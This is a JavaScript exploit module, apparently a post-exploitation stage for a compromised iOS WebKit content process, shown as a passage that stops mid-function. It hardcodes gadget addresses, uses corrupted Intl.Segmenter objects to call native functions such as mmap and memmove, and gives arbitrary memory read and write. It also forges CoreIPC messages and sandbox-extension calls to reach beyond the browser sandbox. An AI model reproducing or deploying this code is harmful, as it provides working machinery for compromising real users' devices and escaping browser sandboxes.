/* sys_extras.js -- standalone Air 24A437 B2 x0-x5 + CoreIPC injector.
 *
 * Self-contained module for an already-held Air page (iOS 27.0 / 24A437).
 * It attaches two namespaces to the live window.sys:
 *
 *   window.sys.b2       true x0-x5 dispatcher + _mmap + _mach_vm_update
 *   window.sys.coreipc  A1 Connection+0x48 freeze/patch/wake CoreIPC sender,
 *                       top-5 payload builders, sandbox-extension consume,
 *                       token extraction/parsing and generic Encoder patch
 *
 * No top-level reload is needed.  Load it in the live parent page with
 * WebInspector eval, or fetch+eval it from a same-origin Halfboard iframe
 * (the module detects a parent window.sys and attaches there).  It also
 * defines window.__ncSysExtras (and __ncSysExtrasInstall).
 *
 * Safety model:
 *   - Every slot qword and instruction prefix is gated read-only, fail closed,
 *     before any chunk/UText write or native call.
 *   - B2 uses fresh NCX.mk chunks/provider tables and a fresh Segmenter
 *     iterator per call; no page/global registry state is written.
 *   - CoreIPC uses direct D-A __platform_memset/__platform_memmove byte
 *     operations (never write64Any/IndexingHeader on Connection/Encoder),
 *     snapshots/validates Connection invariants, restores +0x48 on every
 *     path including the outer catch (STAY_FROZEN_NO_WAKE if restore fails),
 *     and wakes with document.queryCommandEnabled('undo') (CanUndoRedo
 *     0x117d) with documented fallbacks.
 *   - Net connection sends use WebProcess+0x150 -> +0x18 with dest 0,
 *     async fetch/XHR triggers and a sync-XHR Net wake (0x10fe) or cookie
 *     fallback (0x10f9).  Sync reads pre-seed one fake PendingSyncReply entry
 *     while frozen ({S,0,0,0}, size +0x10c=1 last), capture the 0x10e5 reply
 *     Decoder without freeing it, copy payload, then zero entry+0x08 and
 *     size=0.  pumpIncoming is bounded (maxIters/timeoutMs).
 *   - B2 _mmap refuses MAP_FIXED without opts.allowFixed and a validated
 *     runtime gap; PROT_EXEC/MAP_JIT need explicit allow flags; fd=-1 (NaN
 *     bit pattern) is refused (use fd=0 for MAP_ANON, as XNU accepts).
 *
 * Node: module.exports = { makeApi, makeB2, makeCoreIPC, B2_ADDR, ... }.
 */
(function (root, factory) {
  "use strict";
  var mod = factory(root);
  if (typeof module !== "undefined" && module.exports) {
    module.exports = mod;
  }
  if (root && typeof root === "object" && root.window === root) {
    try {
      var tw = root;
      try {
        if (root.parent && root.parent !== root && root.parent.window &&
            (root.parent.window.sys || root.parent.window.NCSYS)) tw = root.parent;
      } catch (eP) {}
      var api = mod.makeApi(tw);
      root.__ncSysExtras = api;
      root.__ncSysExtrasInstall = function (sysObj, w) {
        return api.attach(sysObj || tw.sys || tw.NCSYS, w || tw);
      };
      try {
        tw.__ncSysExtras = api;
        tw.__ncSysExtrasInstall = function (sysObj, w) {
          return api.attach(sysObj || tw.sys || tw.NCSYS, w || tw);
        };
      } catch (eT) {}
      api.attach(tw.sys || tw.NCSYS, tw);
    } catch (e0) {}
  }
})(typeof globalThis !== "undefined" ? globalThis : this, function (root) {
  "use strict";

  var VERSION = "1.0";
  var MASK39 = 0x7fffffffffn;
  var U64 = 0xffffffffffffffffn;
  var MAGIC = 0x345ad82cn;
  var FILL = 0x61002000210061n;
  var XS = "a! ";
  for (var xi = 0; xi < 199; xi++) XS += "a! ";

  /* ---- Air 24A437 B2 / helper table ---------------------------------- */
  var B2_ADDR = {
    invoke: {
      name: "invoke", slot: 0x1ebecba28n, target: 0x1abde7cd8n,
      gates: [[0n, 0xa9bd57f6d503237fn]]
    },
    setter: {
      name: "setter", slot: 0x2d2905c68n, target: 0x2b7006e68n,
      gates: [[0n, 0xf9400429f9400408n], [0x2cn, 0xa9432525a9432104n]],
      copies: [
        { slot: 0x2d2905c68n, target: 0x2b7006e68n },
        { slot: 0x2d2905dc0n, target: 0x2b7008300n },
        { slot: 0x2d2905f18n, target: 0x2b7009764n }
      ]
    },
    b2Primary: {
      name: "b2Primary", slot: 0x1e8fd8938n, target: 0x183ece474n,
      gates: [
        [0n, 0xd100c3ffd503237fn], [0x10n, 0xf9400014910083fdn],
        [0x20n, 0x71000d1f321f0108n], [0x30n, 0xb4000068f9402288n]
      ]
    },
    b2Alt: {
      name: "b2Alt", slot: 0x1e8fdb650n, target: 0x1840012c4n,
      gates: [
        [0n, 0xd100c3ffd503237fn], [0x10n, 0xf9400014910083fdn],
        [0x20n, 0x71000d1f321f0108n], [0x30n, 0xb4000068f9402288n]
      ]
    },
    b2Backup: {
      name: "b2Backup", slot: 0x1e8fd76e0n, target: 0x183cef28cn,
      gates: [
        [0n, 0xa9be4ff4d503237fn], [0x10n, 0x39434408aa0003f3n],
        [0x20n, 0xb4000068f9402268n], [0x30n, 0xb4000040f9401660n]
      ]
    },
    pivot: {
      name: "pivot", slot: 0x1eb3a9308n, target: 0x1a353425cn,
      gates: [[0n, 0xd61f087fa9400003n]]
    },
    retcap: {
      name: "retcap", slot: 0x1ef1affa8n, target: 0x1d2b7ed30n,
      gates: [
        [0n, 0xa9be4ff4d503237fn], [8n, 0x910043fda9017bfdn],
        [0x10n, 0xf9400808aa0003f3n], [0x18n, 0xf9001260d63f091fn],
        [0x20n, 0xa8c24ff4a9417bfdn]
      ],
      tail: { at: 0x28n, mask: 0xffffffffn, q: 0xd65f0fffn }
    },
    memset: {
      name: "memset", slot: 0x1e9c0cc88n, target: 0x18c377940n,
      gates: [[0n, 0xb200c3e392401c21n], [8n, 0x4e080c209b037c21n]]
    },
    memmove: {
      name: "memmove", slot: 0x1e9c0cc78n, target: 0x18c377fa0n,
      gates: [[0n, 0xeb02007fcb010003n], [8n, 0xaa0003e354000e43n]]
    },
    getgid: {
      name: "getgid", slot: 0x271421dc0n, target: 0x237f0431cn,
      gates: [[0n, 0xd4001001d28005f0n]]
    },
    mmap: {
      name: "mmap", slot: 0x1e84fc4b8n, target: 0x237efdd8cn,
      gates: [
        [0n, 0xa9bd57f6d503237fn], [8n, 0xa9027bfda9014ff4n],
        [0x10n, 0xaa0403f5910083fdn], [0x18n, 0xaa0103f3aa0303f4n],
        [0x20n, 0xb4000053370800e3n], [0x28n, 0x528002c0370000d4n]
      ]
    },
    machVmUpdate: {
      name: "machVmUpdate", slot: 0x271c334d8n, target: 0x237f16fb0n,
      gates: [[0n, 0x7103fc1f14002715n]],
      extra: [{ addr: 0x237f20c04n, q: 0xa9bb6ffcd503237fn }]
    },
    sandboxConsume: {
      name: "sandboxConsume", slot: 0x271421e58n, target: 0x2c34a7560n,
      gates: [[0n, 0xd10183ffd503237fn]]
    },
    sandboxIssueFile: {
      name: "sandboxIssueFile", slot: 0x271421e60n, target: 0x2c34a6e98n,
      gates: [[0n, 0x90000026aa0103e8n]]
    },
    sandboxRelease: {
      name: "sandboxRelease", slot: 0x271421e70n, target: 0x2c34a77ecn,
      gates: [[0n, 0xd100c3ffd503237fn]]
    }
  };

  var B2_NAMES = {
    "memset": "memset", "__platform_memset": "memset",
    "memmove": "memmove", "__platform_memmove": "memmove",
    "mmap": "mmap", "_mmap": "mmap",
    "machvmupdate": "machVmUpdate", "mach_vm_update": "machVmUpdate",
    "_mach_vm_update": "machVmUpdate",
    "mach_vm_update_pointers_with_remote_tags": "machVmUpdate",
    "_mach_vm_update_pointers_with_remote_tags": "machVmUpdate",
    "getgid": "getgid", "_getgid": "getgid",
    "sandboxconsume": "sandboxConsume",
    "_sandbox_extension_consume": "sandboxConsume",
    "sandboxissuefile": "sandboxIssueFile",
    "_sandbox_extension_issue_file": "sandboxIssueFile",
    "sandboxrelease": "sandboxRelease",
    "_sandbox_extension_release": "sandboxRelease"
  };

  var B2_LAYOUT = {
    CHUNK: 0x2000, P3: 0x680, P: 0x700, B: 0x780, Q: 0x800,
    P2: 0x900, STAGE: 0x1000, STAGE_LEN: 0x800,
    X8: 0x1800, X9: 0x1900, SCRATCH: 0x1c00, SCRATCH_LEN: 0x400
  };

  /* ---- CoreIPC / A1 Air 24A437 table -------------------------------- */
  var COREIPC_ADDR = {
    invoke: {
      name: "invoke", slot: 0x1ebecba28n, target: 0x1abde7cd8n,
      gates: [[0n, 0xa9bd57f6d503237fn]]
    },
    da: {
      name: "da", slot: 0x1e8fe5fc8n, target: 0x184191238n,
      gates: [[0n, 0xb40000c8f9400008n]]
    },
    memset: {
      name: "memset", slot: 0x1e9c0cc88n, target: 0x18c377940n,
      gates: [[0n, 0xb200c3e392401c21n], [8n, 0x4e080c209b037c21n]]
    },
    memmove: {
      name: "memmove", slot: 0x1e9c0cc78n, target: 0x18c377fa0n,
      gates: [[0n, 0xeb02007fcb010003n], [8n, 0xaa0003e354000e43n]]
    },
    webkit: {
      name: "webkit", slot: null, target: null,
      data: [
        { addr: 0x19cae3b9cn, hex: "082041391f05007161080054",
          what: "sendOutgoingMessages +0x48 gate" },
        { addr: 0x19de24044n, hex: "0884009108fddf081f050071a1190054",
          what: "sendMessageImpl m_isValid gate" },
        { addr: 0x19de24154n, hex: "1f0319eb40000054740300b6",
          what: "sendMessageImpl deque/qos dispatch condition" },
        { addr: 0x19cb26ee8n, hex: "8a85d794e803002a420340b2030160b2",
          what: "sendSyncMessage qos optional engaged bit32" }
      ]
    }
  };

  /* ---- small helpers -------------------------------------------------- */
  function hx(v) {
    if (v === null || v === undefined) return null;
    try { return "0x" + BigInt(v).toString(16); }
    catch (e) { return String(v); }
  }
  function pad2(n) {
    var s = (n & 0xff).toString(16);
    return s.length < 2 ? "0" + s : s;
  }
  function hexOf(u8) {
    var s = "";
    for (var i = 0; i < u8.length; i++) s += pad2(u8[i]);
    return s;
  }
  function bytesFromHex(hex) {
    var s = String(hex || "").replace(/^0x/i, "").replace(/[^0-9a-fA-F]/g, "");
    var out = new Uint8Array(s.length >> 1);
    for (var i = 0; i < out.length; i++)
      out[i] = parseInt(s.substr(i * 2, 2), 16);
    return out;
  }
  function bytesOf(v) {
    if (v == null) return null;
    if (typeof Uint8Array !== "undefined" && v instanceof Uint8Array) return v;
    if (typeof ArrayBuffer !== "undefined" && v instanceof ArrayBuffer) return new Uint8Array(v);
    if (Array.isArray(v)) {
      var a = new Uint8Array(v.length);
      for (var i = 0; i < v.length; i++) a[i] = v[i] & 0xff;
      return a;
    }
    if (typeof v === "string") {
      if (/^0x[0-9a-fA-F]*$/.test(v.trim())) return bytesFromHex(v.trim());
      var b = new Uint8Array(v.length);
      for (var j = 0; j < v.length; j++) b[j] = v.charCodeAt(j) & 0xff;
      return b;
    }
    if (v && typeof v.length === "number") {
      var c = new Uint8Array(v.length);
      for (var k = 0; k < v.length; k++) c[k] = v[k] & 0xff;
      return c;
    }
    return null;
  }
  function concatBytes(a, b) {
    var out = new Uint8Array(a.length + b.length);
    out.set(a, 0); out.set(b, a.length);
    return out;
  }
  function toBig(v) {
    if (v === null || v === undefined) return null;
    try {
      if (typeof v === "bigint") return v;
      if (typeof v === "number") {
        if (!isFinite(v) || Math.floor(v) !== v || v < 0 ||
            !Number.isSafeInteger(v)) return null;
        return BigInt(v);
      }
      if (typeof v === "string") {
        var s = v.trim();
        if (/^0x[0-9a-f]+$/i.test(s)) return BigInt(s);
        if (/^\d+$/.test(s)) return BigInt(s);
      }
    } catch (e) {}
    return null;
  }
  function coerceU64(v) {
    var b = toBig(v);
    if (b === null || b < 0n || b > U64) return null;
    return b;
  }
  function isNaNPattern(q) {
    return (q & 0x7ff0000000000000n) === 0x7ff0000000000000n &&
           (q & 0x000fffffffffffffn) !== 0n;
  }
  function normPtr(v) {
    return v == null ? null : (BigInt(v) & 0x00ffffffffffffffn);
  }
  function isAddr(p) {
    if (p == null) return false;
    p = BigInt(p);
    return p > 0x10000n && p < 0x8000000000n && (p & 7n) === 0n;
  }
  function u16le(b, o) { return (b[o] | (b[o + 1] << 8)) & 0xffff; }
  function u32le(b, o) {
    return ((b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) |
             (b[o + 3] << 24)) >>> 0);
  }
  function u64le(b, o) {
    var q = 0n;
    for (var i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[o + i] & 0xff);
    return q;
  }
  function le64(v) {
    v = BigInt(v);
    var a = new Uint8Array(8);
    for (var i = 0; i < 8; i++) { a[i] = Number(v & 0xffn); v >>= 8n; }
    return a;
  }
  function round4(n) { return (n + 3) & ~3; }
  function alignUpVal(n, a) { return (n + a - 1) & ~(a - 1); }
  function uuid4ForWin(win) {
    var b = new Uint8Array(16), got = false;
    try {
      if (win && win.crypto && typeof win.crypto.getRandomValues === "function") {
        win.crypto.getRandomValues(b); got = true;
      }
    } catch (e) {}
    if (!got) for (var i = 0; i < 16; i++) b[i] = Math.floor(Math.random() * 256);
    b[6] = (b[6] & 0x0f) | 0x40;
    b[8] = (b[8] & 0x3f) | 0x80;
    var h = hexOf(b);
    return h.slice(0, 8) + "-" + h.slice(8, 12) + "-" + h.slice(12, 16) +
      "-" + h.slice(16, 20) + "-" + h.slice(20, 32);
  }
  /* Parse a genuine WebContent->Network 0x0269 RegisterBlobURL body and
   * extract its PolicyContainer/topOrigin tail.  Used to bind an internal
   * file-backed blob to a public blob URL whose top origin matches the page
   * (BlobRegistryImpl's filesInBlob origin check). */
  function parseBlobBindTemplate(body) {
    try {
      var b = bytesOf(body);
      if (!b || b.length < 18) return { ok: false, e: "short" };
      if (u16le(b, 2) !== 0x0269)
        return { ok: false, e: "not-0x269", name: hx(u16le(b, 2)) };
      function rdStr(o) {
        if (o + 5 > b.length) return { ok: false, e: "str-bounds" };
        var len = u32le(b, o);
        if (len === 0xffffffff)
          return { ok: true, value: null, next: o + 4 };
        if (b[o + 4] !== 1) return { ok: false, e: "utf16" };
        if (o + 5 + len > b.length) return { ok: false, e: "str-len" };
        var s = "";
        for (var i = 0; i < len; i++) s += String.fromCharCode(b[o + 5 + i]);
        return { ok: true, value: s, next: o + 5 + len };
      }
      var u = rdStr(16);
      if (!u.ok) return u;
      var su = rdStr(alignUpVal(u.next, 4));
      if (!su.ok) return su;
      var tailStart = alignUpVal(su.next, 8);
      if (tailStart >= b.length) return { ok: false, e: "tail-empty" };
      var tail = b.slice(tailStart), pad = b.slice(su.next, tailStart);
      return { ok: true, url: u.value, srcURL: su.value,
               endSrc: su.next, tailStart: tailStart, pad: pad, tail: tail,
               padHex: hexOf(pad), tailHex: hexOf(tail), len: b.length };
    } catch (e) {
      return { ok: false, e: "throw",
               m: String(e && e.message || e).slice(0, 120) };
    }
  }

  function makeEnv(win) {
    try {
      if (!win) return { e: "no-window" };
      var pg = win.__pg;
      if (!pg || pg.g !== 1) return { e: "no-pg" };
      var R = win.__rr || win.read64Any;
      var A = win.addrof;
      var X = win.NCX;
      if (typeof R !== "function" || typeof A !== "function" || !X)
        return { e: "noprim" };
      if (typeof X.V !== "function" || typeof X.f !== "function" ||
          typeof X.bits !== "function" || typeof X.mk !== "function")
        return { e: "noncx" };
      var S = toBig(pg.S);
      if (S === null || S < 0n || S >= 0x20000000n || (S & 0x3fffn) !== 0n)
        return { e: "slide", S: hx(pg.S) };
      var pf = toBig(pg.pf);
      if (pf === null || pf === 0n) return { e: "pf" };
      return {
        win: win, pg: pg, R: R, A: A, X: X, V: X.V, f: X.f,
        bits: X.bits, mk: X.mk, S: S, pf: pf,
        Seg: (win.Intl && win.Intl.Segmenter) ||
             (typeof Intl !== "undefined" && Intl.Segmenter) || null
      };
    } catch (e) {
      return { e: "env", m: String(e && e.message || e).slice(0, 120) };
    }
  }

  function rqAligned(env, a) {
    a = BigInt(a);
    try {
      var v = env.R(a);
      if (v !== null && v !== undefined) return BigInt(v);
    } catch (e) {}
    try {
      var RTG = env.win.retarget, RSP = env.win.restorePtr, ARR = env.win.__ARR;
      if (typeof RTG === "function" && typeof RSP === "function" && ARR) {
        var KS = ["0", "1", "2", "3"];
        for (var k = 0; k < 4; k++) {
          var base = (k === 0) ? a : (a - 8n * BigInt(k));
          if (base < 0n || (base & 7n) !== 0n) break;
          var ok = false;
          try { ok = !!RTG(base); } catch (e1) { ok = false; }
          if (!ok) continue;
          var vv = null;
          try { vv = ARR[KS[k]]; } catch (e2) { vv = null; }
          try { RSP(); } catch (e3) {}
          if (typeof vv === "number") {
            try { return env.bits(vv); } catch (e4) {}
          }
        }
      }
    } catch (e5) {}
    return null;
  }

  function qAt(env, a) {
    a = BigInt(a);
    var rem = a & 7n, base = a - rem;
    if (rem === 0n) return rqAligned(env, base);
    var lo = rqAligned(env, base), hi = rqAligned(env, base + 8n);
    if (lo === null || hi === null) return null;
    var sh = rem * 8n;
    return ((lo >> sh) | (hi << (64n - sh))) & U64;
  }

  function readQAny(env, mem, a) {
    var v = qAt(env, a);
    if (v !== null && v !== undefined) return v;
    if (mem && mem.ready) {
      try {
        var b = mem.readBytes(a, 8);
        if (b && b.ok) return u64le(b.bytes, 0);
      } catch (e) {}
    }
    return null;
  }

  /* ---- gate machinery -------------------------------------------------- */
  function gateOne(env, mem, spec, slotB, targetB, gates, extra, tail) {
    var S = env.S;
    var g = {
      name: spec && spec.name ? spec.name : "target",
      slot: slotB == null ? null : hx(slotB),
      live: slotB == null ? null : hx(slotB + S),
      target: hx(targetB), want: targetB == null ? null : hx(targetB + S),
      qword: null, masked: null, code: [], extra: [], ok: false, why: null
    };
    if (targetB == null || targetB < 0x180000000n ||
        targetB >= 0x4000000000n || (targetB & 3n) !== 0n) {
      g.why = "target-range";
      return g;
    }
    if (slotB != null) {
      var q = readQAny(env, mem, slotB + S);
      g.qword = hx(q);
      if (q == null || q === 0n) { g.why = "no-qword"; return g; }
      g.masked = hx(q & MASK39);
      if ((q & MASK39) !== targetB + S) {
        g.why = "masked-mismatch";
        g.delta = hx((q & MASK39) - (targetB + S));
        return g;
      }
    }
    var live = targetB + S;
    if (gates && gates.length) {
      for (var i = 0; i < gates.length; i++) {
        var off = gates[i][0], want = gates[i][1];
        var got = readQAny(env, mem, live + off);
        g.code.push({ at: hx(off), want: hx(want), got: hx(got) });
        if (got !== want) { g.why = "shape@" + hx(off); return g; }
      }
    } else {
      g.why = "no-code-gate";
      return g;
    }
    if (extra && extra.length) {
      for (var j = 0; j < extra.length; j++) {
        var ea = extra[j].addr + S;
        var eq = readQAny(env, mem, ea);
        g.extra.push({ addr: hx(extra[j].addr), want: hx(extra[j].q),
                       got: hx(eq) });
        if (eq !== extra[j].q) { g.why = "extra@" + hx(extra[j].addr); return g; }
      }
    }
    if (tail) {
      var tq = readQAny(env, mem, live + tail.at);
      g.tail = { at: hx(tail.at), mask: hx(tail.mask),
                 want: hx(tail.q), got: hx(tq) };
      if (tq == null || (tq & tail.mask) !== tail.q) {
        g.why = "tail"; return g;
      }
    }
    g.ok = true;
    return g;
  }

  function gateSpec(env, mem, key) {
    var spec = B2_ADDR[key] || COREIPC_ADDR[key];
    if (!spec) return { name: key, ok: false, why: "unknown-spec" };
    var g = gateOne(env, mem, spec, spec.slot, spec.target, spec.gates,
                    spec.extra, spec.tail);
    if (spec.copies) {
      var copies = [], all = true;
      for (var i = 0; i < spec.copies.length; i++) {
        var c = spec.copies[i];
        var cg = gateOne(env, mem, { name: spec.name + "[" + i + "]" },
                         c.slot, c.target, spec.gates, spec.extra, spec.tail);
        copies.push(cg);
        if (!cg.ok) all = false;
      }
      g.copies = copies;
      g.copiesOk = all;
      if (g.ok && !all) { g.ok = false; g.why = "setter-copy-gate"; }
    }
    return g;
  }

  function gateWebkit(env, mem) {
    var rows = COREIPC_ADDR.webkit.data;
    var out = { name: "webkit", ok: true, checks: [] };
    if (!mem || !mem.ready) { out.ok = false; out.why = "no-mem"; return out; }
    for (var i = 0; i < rows.length; i++) {
      var r = rows[i];
      var b = mem.readBytes(r.addr + env.S, r.hex.length / 2);
      var got = b && b.ok ? hexOf(b.bytes) : null;
      var row = { addr: hx(r.addr), what: r.what, want: r.hex, got: got,
                  ok: got === r.hex };
      out.checks.push(row);
      if (!row.ok) out.ok = false;
    }
    return out;
  }

  /* ---- CoreIPC direct D-A memory operations ---------------------------- */
  function makeMemIO(env, gates) {
    var S = env.S, X = env.X, R = env.R, A = env.A, V = env.V, F = env.f,
        bits = env.bits, mk = env.mk, pf = env.pf, Seg = env.Seg;
    if (!Seg) return { ready: false, e: "no-intl" };
    var qInv = gates.invoke.qword ? BigInt(gates.invoke.qword) : null;
    var qDA = gates.da.qword ? BigInt(gates.da.qword) : null;
    var qMs = gates.memset.qword ? BigInt(gates.memset.qword) : null;
    var qMv = gates.memmove.qword ? BigInt(gates.memmove.qword) : null;
    if (!qInv || !qDA || !qMs || !qMv) return { ready: false, e: "gate-q" };
    var C = mk(1024), T2 = mk(24), SCR = mk(512);
    var h = qAt(env, A(C) + 8n), Tb = qAt(env, A(T2) + 8n),
        hs = qAt(env, A(SCR) + 8n);
    if (h === null || Tb === null || hs === null ||
        (h & 7n) !== 0n || (Tb & 7n) !== 0n || (hs & 7n) !== 0n)
      return { ready: false, e: "chunk" };
    var FILL = F(0x61002000210061n);
    for (var ci = 0; ci < 1024; ci++) C[ci] = FILL;
    var nl = qAt(env, pf + 0x18n) || 0n;
    for (var ti = 0; ti < 14; ti++) {
      var tq = qAt(env, pf + 8n * BigInt(ti));
      if (!tq) tq = nl;
      T2[ti] = F(tq);
      if (bits(T2[ti]) !== tq) return { ready: false, e: "tfill" };
    }
    T2[4] = F(qInv);
    if (bits(T2[4]) !== qInv) return { ready: false, e: "tfill4" };
    var cellErr = null;
    function putC(off, v) {
      v = BigInt(v) & U64;
      if (isNaNPattern(v)) { cellErr = "nan@" + hx(off); return false; }
      var i = Number(off >> 3n);
      if (!Number.isInteger(i) || i < 0 || i >= 1024) {
        cellErr = "idx@" + hx(off); return false;
      }
      var d = F(v);
      if (bits(d) !== v) { cellErr = "bits@" + hx(off); return false; }
      C[i] = d;
      if (typeof C[i] !== "number" || bits(C[i]) !== v) {
        cellErr = "cell@" + hx(off); return false;
      }
      return true;
    }
    function rec3(qF, x0, x1, x2) {
      cellErr = null;
      var P = 0x700n, B = 0x740n, P2 = 0x800n;
      var ok = true;
      ok = putC(P + 0x00n, x1) && ok;
      ok = putC(P + 0x08n, 0n) && ok;
      ok = putC(P + 0x10n, 0n) && ok;
      ok = putC(P + 0x18n, h + P2) && ok;
      ok = putC(P + 0x20n, 0n) && ok;
      ok = putC(P + 0x28n, 0n) && ok;
      ok = putC(P + 0x30n, (h + B) | 2n) && ok;
      ok = putC(P + 0x38n, 0n) && ok;
      ok = putC(P + 0x40n, 0n) && ok;
      ok = putC(B + 0x00n, qDA) && ok;
      ok = putC(B + 0x08n, 0n) && ok;
      ok = putC(B + 0x10n, 0n) && ok;
      ok = putC(P2 + 0x00n, 0n) && ok;
      ok = putC(P2 + 0x08n, x0) && ok;
      ok = putC(P2 + 0x10n, qF) && ok;
      ok = putC(P2 + 0x18n, 0n) && ok;
      ok = putC(P2 + 0x20n, 0n) && ok;
      ok = putC(P2 + 0x28n, 0n) && ok;
      ok = putC(P2 + 0x30n, x2) && ok;
      ok = putC(P2 + 0x38n, 0n) && ok;
      ok = putC(P2 + 0x40n, 0n) && ok;
      if (!ok) return { e: "cell", why: cellErr };
      T2[4] = F(qInv);
      if (bits(T2[4]) !== qInv || qAt(env, Tb + 0x20n) !== qInv)
        return { e: "tab" };
      var g = new Seg("en", { granularity: "sentence" }).segment(XS);
      var t = g[Symbol.iterator]();
      var u = (qAt(env, A(t) + 0x10n) || 0n) + 0x88n;
      if ((qAt(env, u) & 0xffffffffn) !== MAGIC)
        return { e: "magic", u: hx(u) };
      var r = 1;
      function pfld(a, v) {
        try { env.V(a, v); } catch (e) {}
        return qAt(env, a) === v;
      }
      r = r && pfld(u + 0x18n, 0x1000000000000n);
      r = r && pfld(u + 0x28n, 0x8000000100000000n);
      r = r && pfld(u + 0x30n, h);
      r = r && pfld(u + 0x38n, Tb);
      r = r && pfld(u + 0x70n, 1n);
      r = r && pfld(u + 0x10n, h + P);
      var start = null;
      try { env.V(u + 0x20n, 0n); } catch (e1) {}
      if (qAt(env, u + 0x20n) === 0n) start = 0n;
      else {
        try { env.V(u + 0x20n, 0x8000000000000000n); } catch (e2) {}
        if (qAt(env, u + 0x20n) === 0x8000000000000000n)
          start = 0x8000000000000000n;
      }
      if (!r || start === null)
        return { e: "plant", r: r, start: hx(start), u: hx(u) };
      var xe = "";
      try { t.next(); } catch (e3) {
        xe = String(e3 && e3.message || e3).slice(0, 120);
      }
      return { xe: xe, h: h, C: C };
    }
    function readBytes(addr, len) {
      try { addr = BigInt(addr); } catch (e) { return { ok: false, e: "addr" }; }
      len = Number(len);
      if (!(len >= 1 && len <= 0x1000))
        return { ok: false, e: "len", len: len };
      var rr = rec3(qMv, hs, addr, BigInt(len));
      if (rr.e) return { ok: false, e: rr.e, detail: rr };
      if (rr.xe !== "") return { ok: false, e: "xe", xe: rr.xe };
      var out = new Uint8Array(len);
      var nq = Math.ceil(len / 8);
      for (var i = 0; i < nq; i++) {
        var cell = SCR[i];
        var q;
        if (typeof cell === "number" && cell === cell) {
          q = bits(cell);
        } else {
          /* Some raw qwords (e.g. Connection+0x170 on Air) land as a
             non-number/hole cell when copied into the JS double array.
             Re-read just this qword as two 4-byte halves into a zeroed
             cell: the untouched high half is zero, so the value stays a
             normal JS number and the raw bits are recovered exactly. */
          SCR[0] = 0;
          var rl = rec3(qMv, hs, addr + BigInt(i * 8), 4n);
          if (rl.e || rl.xe !== "")
            return { ok: false, e: "cell", i: i, detail: rl };
          var lo = bits(SCR[0]) & 0xffffffffn;
          SCR[0] = 0;
          var rh = rec3(qMv, hs, addr + BigInt(i * 8 + 4), 4n);
          if (rh.e || rh.xe !== "")
            return { ok: false, e: "cell", i: i, detail: rh };
          var hi = bits(SCR[0]) & 0xffffffffn;
          q = lo | (hi << 32n);
        }
        for (var b = 0; b < 8; b++) {
          var idx = i * 8 + b;
          if (idx < len) out[idx] = Number((q >> BigInt(8 * b)) & 0xffn);
        }
      }
      return { ok: true, bytes: out };
    }
    function writeBytes(addr, bytes) {
      try { addr = BigInt(addr); } catch (e) { return { ok: false, e: "addr" }; }
      bytes = bytesOf(bytes);
      if (!bytes) return { ok: false, e: "bytes" };
      var len = bytes.length;
      if (!(len >= 1 && len <= 0x1000))
        return { ok: false, e: "len", len: len };
      var nq = Math.ceil(len / 8);
      var qs = [], hasNaN = false;
      for (var i = 0; i < nq; i++) {
        var q = 0n;
        for (var b = 0; b < 8; b++) {
          var idx = i * 8 + b;
          if (idx < len) q |= BigInt(bytes[idx]) << BigInt(8 * b);
        }
        if (isNaNPattern(q)) hasNaN = true;
        qs.push(q);
      }
      if (hasNaN) {
        /* A NaN-pattern qword (e.g. -1 in a PolicyContainer 0x0269 tail)
           cannot survive a JS double scratch cell.  Write the whole buffer
           in <=4-byte chunks instead: the untouched high half is zero, so
           every staged cell is an ordinary number and bytes stay exact. */
        for (var co = 0; co < len; co += 4) {
          var clen = Math.min(4, len - co);
          var cq = 0n;
          for (var cb = 0; cb < clen; cb++)
            cq |= BigInt(bytes[co + cb]) << BigInt(8 * cb);
          var cd = F(cq);
          if (bits(cd) !== cq) return { ok: false, e: "stage", i: co };
          SCR[0] = cd;
          if (typeof SCR[0] !== "number" || bits(SCR[0]) !== cq)
            return { ok: false, e: "stagebits", i: co };
          var cr = rec3(qMv, addr + BigInt(co), hs, BigInt(clen));
          if (cr.e) return { ok: false, e: cr.e, detail: cr, off: co };
          if (cr.xe !== "")
            return { ok: false, e: "xe", xe: cr.xe, off: co };
        }
        return { ok: true };
      }
      for (var j = 0; j < nq; j++) {
        var d = F(qs[j]);
        if (bits(d) !== qs[j]) return { ok: false, e: "stage", i: j };
        SCR[j] = d;
        if (typeof SCR[j] !== "number" || bits(SCR[j]) !== qs[j])
          return { ok: false, e: "stagebits", i: j };
      }
      var rr = rec3(qMv, addr, hs, BigInt(len));
      if (rr.e) return { ok: false, e: rr.e, detail: rr };
      if (rr.xe !== "") return { ok: false, e: "xe", xe: rr.xe };
      return { ok: true };
    }
    function setBytes(addr, val, len) {
      try { addr = BigInt(addr); } catch (e) { return { ok: false, e: "addr" }; }
      val = Number(val);
      len = Number(len);
      if (!(len >= 1 && len <= 0x1000)) return { ok: false, e: "len" };
      if (!(val >= 0 && val <= 255)) return { ok: false, e: "val" };
      var rr = rec3(qMs, addr, BigInt(val), BigInt(len));
      if (rr.e) return { ok: false, e: rr.e, detail: rr };
      if (rr.xe !== "") return { ok: false, e: "xe", xe: rr.xe };
      return { ok: true };
    }
    return { ready: true, h: h, C: C, T2: T2, SCR: SCR, hs: hs,
             readBytes: readBytes, writeBytes: writeBytes, setBytes: setBytes,
             q: { invoke: qInv, da: qDA, memset: qMs, memmove: qMv } };
  }

  function coreGates(env) {
    var out = { ok: false, S: hx(env.S), gates: {} };
    var names = ["invoke", "da", "memset", "memmove"];
    var all = true, i, g;
    for (i = 0; i < names.length; i++) {
      g = gateSpec(env, null, names[i]);
      out.gates[names[i]] = g;
      if (!g.ok) all = false;
    }
    if (!all) { out.why = "slot-code"; return out; }
    var mem = makeMemIO(env, out.gates);
    if (!mem.ready) {
      out.gates.mem = { ok: false, e: mem.e };
      out.why = "mem"; return out;
    }
    out.gates.webkit = gateWebkit(env, mem);
    if (!out.gates.webkit.ok) all = false;
    out.ok = all;
    out.mem = mem;
    return out;
  }

  /* ---- B2 API ----------------------------------------------------------- */
  function makeB2(win) {
    function fail(e, extra) {
      var o = { ok: false, e: e };
      if (extra) for (var k in extra) if (extra[k] !== undefined) o[k] = extra[k];
      return o;
    }
    function resolveTarget(env, mem, target) {
      if (typeof target === "string") {
        var key = B2_NAMES[target.toLowerCase()];
        if (!key) return { e: "unknown-target", name: target };
        var g = gateSpec(env, mem, key);
        if (!g.ok) return { e: "gate", gate: g };
        var sp = B2_ADDR[key];
        return { ok: true, key: key, name: sp.name, slot: sp.slot,
                 target: sp.target, qword: BigInt(g.qword), gate: g };
      }
      if (typeof target === "bigint" || typeof target === "number") {
        var nb = coerceU64(target);
        if (nb === null) return { e: "target" };
